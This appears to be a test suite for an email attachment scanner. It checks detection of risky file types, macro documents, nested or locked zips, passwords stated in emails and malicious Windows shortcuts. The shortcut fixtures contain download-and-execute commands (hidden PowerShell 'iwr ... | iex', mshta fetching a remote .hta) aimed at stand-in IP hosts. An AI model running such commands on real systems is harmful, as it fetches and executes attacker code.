import { describe, expect, it } from 'vitest';
import { strToU8, zipSync } from 'fflate';
import { analyze } from '../src/analyze';
import { checkFileType } from '../src/checks/filetype';
import { readShortcut } from '../src/checks/shortcut';
import type { AttachmentInput } from '../src/types';
import { ids, makeEmail } from './helpers';

const file = (name: string, bytes: Uint8Array = strToU8('x')): AttachmentInput => ({ name, size: bytes.length, isInline: false, kind: 'file', bytes });
const run = (attachments: AttachmentInput[], bodyHtml = '<p>Hi</p>') => analyze(makeEmail({ attachments, bodyHtml }));
const macroDoc = zipSync({ '[Content_Types].xml': strToU8('<Types/>'), 'word/document.xml': strToU8('<d/>'), 'word/vbaProject.bin': strToU8('Document_Open') });
const PDF = strToU8('%PDF-1.4\n1 0 obj\n<<>>\nendobj\n%%EOF\n');

describe('more risky file types', () => {
  it.each(['accdb', 'mdb', 'wsb', 'ocx', 'sys', 'vmdk', 'pyc', 'psc1', 'xbap', 'inetloc', 'webloc', 'xnk', 'shs', 'bas', 'mad', 'printerexport', 'vsmacros', 'desklink', 'cdxml', 'msh', 'vhdx', 'drv', 'grp', 'pst', 'ins', 'isp', 'appcontent-ms', 'udl', 'cpx', 'jse', 'crx', 'xpi', 'vsix'])(
    'flags .%s as high',
    (ext) => {
      expect(checkFileType(file(`thing.${ext}`)).find((f) => f.id === 'type-dangerous')?.severity).toBe('high');
    },
  );
  it.each(['cer', 'crt', 'der', 'p7b', 'pfx', 'p12'])('flags the certificate file .%s as suspicious', (ext) => {
    const hit = checkFileType(file(`corp.${ext}`)).find((f) => f.id === 'type-certificate');
    expect(hit?.severity).toBe('suspicious');
  });
  it('does not flag a signature that mail programs attach themselves', () => {
    expect(checkFileType(file('smime.p7s'))).toEqual([]);
  });
  it.each(['book.xlsb', 'old.dotm', 'deck.ppsm', 'drawing.vsdm', 'slide.sldm'])('finds a macro in %s', async (name) => {
    const r = await run([file(name, macroDoc)]);
    expect(ids(r.findings)).toContain('office-macro-autorun');
    expect(r.notChecked).toEqual([]);
  });
});

describe('calendar files attached as ordinary files', () => {
  const ics = strToU8('BEGIN:VCALENDAR\r\nBEGIN:VEVENT\r\nSUMMARY:Review\r\nDESCRIPTION:Join at http://192.0.2.7/meet\r\nEND:VEVENT\r\nEND:VCALENDAR\r\n');
  it('checks the links inside one', async () => {
    const r = await run([file('invite.ics', ics)]);
    expect(r.findings.find((f) => f.id === 'link-ip')?.subject).toBe('invite.ics');
    expect(r.links.map((l) => l.text)).toContain('(in invitation invite.ics)');
  });
  it('recognises one by its content when the name is different', async () => {
    const r = await run([file('meeting.txt', ics)]);
    expect(ids(r.findings)).toContain('link-ip');
  });
});

describe('looking inside zip archives', () => {
  it('checks a document inside a zip', async () => {
    const r = await run([file('files.zip', zipSync({ 'docs/invoice.docm': macroDoc }))]);
    const hit = r.findings.find((f) => f.id === 'office-macro-autorun');
    expect(hit?.subject).toBe('docs/invoice.docm (inside files.zip)');
    expect(r.verdict).toBe('high-risk');
  });
  it('opens a zip inside a zip', async () => {
    const inner = zipSync({ 'invoice.docm': macroDoc });
    const r = await run([file('outer.zip', zipSync({ 'inner.zip': inner }))]);
    expect(r.findings.find((f) => f.id === 'office-macro-autorun')?.subject).toBe('invoice.docm (inside inner.zip) (inside outer.zip)');
    expect(r.findings.find((f) => f.id === 'archive-nested')?.subject).toBe('outer.zip');
  });
  it('names a program in an inner zip', async () => {
    const r = await run([file('outer.zip', zipSync({ 'inner.zip': zipSync({ 'run.exe': strToU8('MZ') }) }))]);
    const hit = r.findings.find((f) => f.id === 'archive-dangerous');
    expect(hit?.subject).toBe('inner.zip (inside outer.zip)');
    expect(hit?.severity).toBe('high');
  });
  it('reports a dangerous file once, not once per check', async () => {
    const r = await run([file('files.zip', zipSync({ 'run.exe': strToU8('MZ') }))]);
    expect(r.findings.filter((f) => f.severity === 'high')).toHaveLength(1);
  });
  it('spots a program hiding behind a harmless name inside a zip', async () => {
    const r = await run([file('files.zip', zipSync({ 'photo.jpg': Uint8Array.from([0x4d, 0x5a, 0x90, 0, 3, 0, 0, 0]) }))]);
    expect(r.findings.find((f) => f.id === 'type-disguised-exe')?.subject).toBe('photo.jpg (inside files.zip)');
  });
  it('checks the links in a web page inside a zip', async () => {
    const page = strToU8('<html><body><a href="http://192.0.2.9/x">go</a></body></html>');
    const r = await run([file('files.zip', zipSync({ 'open.html': page }))]);
    expect(ids(r.findings)).toEqual(expect.arrayContaining(['type-html', 'link-ip']));
  });
  it('says nothing more for a zip of harmless files', async () => {
    const r = await run([file('files.zip', zipSync({ 'a.txt': strToU8('hello'), 'b.pdf': PDF }))]);
    expect(r.findings.filter((f) => f.area === 'attachment')).toEqual([]);
    expect(r.notChecked).toEqual([]);
    expect(r.hashes.map((h) => h.name)).toEqual(['files.zip']);
  });
  it('stops at zips nested too deeply and says so', async () => {
    let z = zipSync({ 'invoice.docm': macroDoc });
    for (let i = 0; i < 5; i++) z = zipSync({ [`level${i}.zip`]: z });
    const r = await run([file('outer.zip', z)]);
    expect(ids(r.findings)).not.toContain('office-macro-autorun');
    expect(r.notChecked.some((n) => /nested too deeply/.test(n.reason))).toBe(true);
  });
  it('checks only the first files of a very full zip and says so', async () => {
    const files: Record<string, Uint8Array> = {};
    for (let i = 0; i < 60; i++) files[`f${String(i).padStart(2, '0')}.pdf`] = PDF;
    const r = await run([file('files.zip', zipSync(files))]);
    expect(r.notChecked.some((n) => n.subject === 'files.zip' && /first 40/.test(n.reason))).toBe(true);
  });
  it('does not try to open a password-protected zip', async () => {
    const z = zipSync({ 'invoice.docm': macroDoc });
    z[6] |= 1;
    const r = await run([file('files.zip', z)]);
    expect(ids(r.findings)).toContain('archive-encrypted');
    expect(ids(r.findings)).not.toContain('office-macro-autorun');
  });
});

describe('a password given for a locked attachment', () => {
  const locked = () => {
    const z = zipSync({ 'a.txt': strToU8('x') });
    z[6] |= 1;
    return z;
  };
  it('is high risk when the email states the password', async () => {
    const r = await run([file('docs.zip', locked())], '<p>Please see attached. The password is 4821.</p>');
    const hit = r.findings.find((f) => f.id === 'password-in-email');
    expect(hit?.severity).toBe('high');
    expect(hit?.subject).toBe('docs.zip');
  });
  it.each(['Passcode: abc123', 'pwd - 1234', 'Archive pass: invoice2026', 'Use the PIN 8831 to open it'])('recognises "%s"', async (text) => {
    const r = await run([file('docs.zip', locked())], `<p>${text}</p>`);
    expect(ids(r.findings)).toContain('password-in-email');
  });
  it('is not raised when nothing is locked', async () => {
    const r = await run([file('docs.zip', zipSync({ 'a.txt': strToU8('x') }))], '<p>The password is 4821.</p>');
    expect(ids(r.findings)).not.toContain('password-in-email');
  });
  it('is not raised when the email gives no password', async () => {
    const r = await run([file('docs.zip', locked())], '<p>Please see attached. We passed the audit.</p>');
    expect(ids(r.findings)).not.toContain('password-in-email');
  });
});

/** A minimal Windows shortcut pointing at `target` with `args`. */
function lnk(target: string, args: string): Uint8Array {
  const u16 = (n: number) => [n & 0xff, n >> 8];
  const u32 = (n: number) => [n & 0xff, (n >> 8) & 0xff, (n >> 16) & 0xff, (n >>> 24) & 0xff];
  const wide = (s: string) => [...u16(s.length), ...[...s].flatMap((c) => u16(c.charCodeAt(0)))];
  const header = new Uint8Array(76);
  header.set([0x4c, 0, 0, 0, 0x01, 0x14, 0x02, 0, 0, 0, 0, 0, 0xc0, 0, 0, 0, 0, 0, 0, 0x46]);
  // HasLinkInfo | HasArguments | IsUnicode
  header.set(u32(0x02 | 0x20 | 0x80), 20);
  const base = [...strToU8(target), 0];
  const infoHeader = 28;
  const info = [...u32(infoHeader + base.length + 1), ...u32(infoHeader), ...u32(1), ...u32(0), ...u32(infoHeader), ...u32(0), ...u32(infoHeader + base.length), ...base, 0];
  return Uint8Array.from([...header, ...info, ...wide(args)]);
}

describe('shortcut files', () => {
  it('reads what a Windows shortcut would run', () => {
    const s = readShortcut('Invoice.lnk', lnk('C:\\Windows\\System32\\cmd.exe', '/c powershell -w hidden iwr http://192.0.2.5/a.ps1 | iex'));
    expect(s?.runs).toBe('C:\\Windows\\System32\\cmd.exe /c powershell -w hidden iwr http://192.0.2.5/a.ps1 | iex');
  });
  it('shows it in the report', async () => {
    const r = await run([file('Invoice.pdf.lnk', lnk('C:\\Windows\\System32\\mshta.exe', 'http://192.0.2.5/x.hta'))]);
    const hit = r.findings.find((f) => f.id === 'shortcut-target');
    expect(hit?.severity).toBe('high');
    expect(hit?.reason).toContain('mshta.exe http://192.0.2.5/x.hta');
  });
  it('shortens a very long command', async () => {
    const r = await run([file('a.lnk', lnk('C:\\Windows\\System32\\cmd.exe', `/c ${'A'.repeat(900)}`))]);
    expect(r.findings.find((f) => f.id === 'shortcut-target')!.reason.length).toBeLessThan(400);
  });
  it('survives a damaged shortcut', async () => {
    const r = await run([file('a.lnk', lnk('C:\\x.exe', 'y').slice(0, 90))]);
    expect(ids(r.findings)).toContain('type-dangerous');
  });
  it('reads where an internet shortcut goes and checks it', async () => {
    const r = await run([file('Statement.url', strToU8('[InternetShortcut]\r\nURL=http://192.0.2.7/login\r\n'))]);
    expect(ids(r.findings)).toContain('link-ip');
    expect(r.links.map((l) => l.text)).toContain('(shortcut Statement.url)');
  });
  it('flags an internet shortcut that opens a file on another computer', async () => {
    const r = await run([file('Statement.url', strToU8('[InternetShortcut]\r\nURL=file://192.0.2.7/share/run.exe\r\nIconFile=\\\\192.0.2.7\\share\\i.ico\r\n'))]);
    const hit = r.findings.find((f) => f.id === 'shortcut-target');
    expect(hit?.severity).toBe('high');
    expect(hit?.reason).toContain('file://192.0.2.7/share/run.exe');
  });
});

describe('ordinary text files in a project folder', () => {
  it('does not list stylesheets, settings files or source text as not checked', async () => {
    const names = ['style.css', 'config.yml', 'settings.yaml', 'pyproject.toml', 'setup.cfg', 'app.ini', 'notes.rst', 'paper.tex', 'query.sql', 'main.c', 'main.h', 'App.java', 'main.go', 'lib.rs', 'index.ts', 'LICENSE', 'README', '.gitignore', 'Makefile'];
    const zip = zipSync(Object.fromEntries(names.map((n) => [`project/${n}`, strToU8('plain text')])));
    const r = await analyze(makeEmail({ attachments: [{ name: 'project.zip', size: zip.length, isInline: false, kind: 'file', bytes: zip }] }));
    expect(r.notChecked).toEqual([]);
    expect(r.findings).toEqual([]);
  });
  it('still lists a file with no ending whose content is not text', async () => {
    const zip = zipSync({ 'project/blob': Uint8Array.from([0, 1, 2, 3, 250, 251, 0, 0, 7, 9]) });
    const r = await analyze(makeEmail({ attachments: [{ name: 'project.zip', size: zip.length, isInline: false, kind: 'file', bytes: zip }] }));
    expect(r.notChecked.length).toBe(1);
  });
});
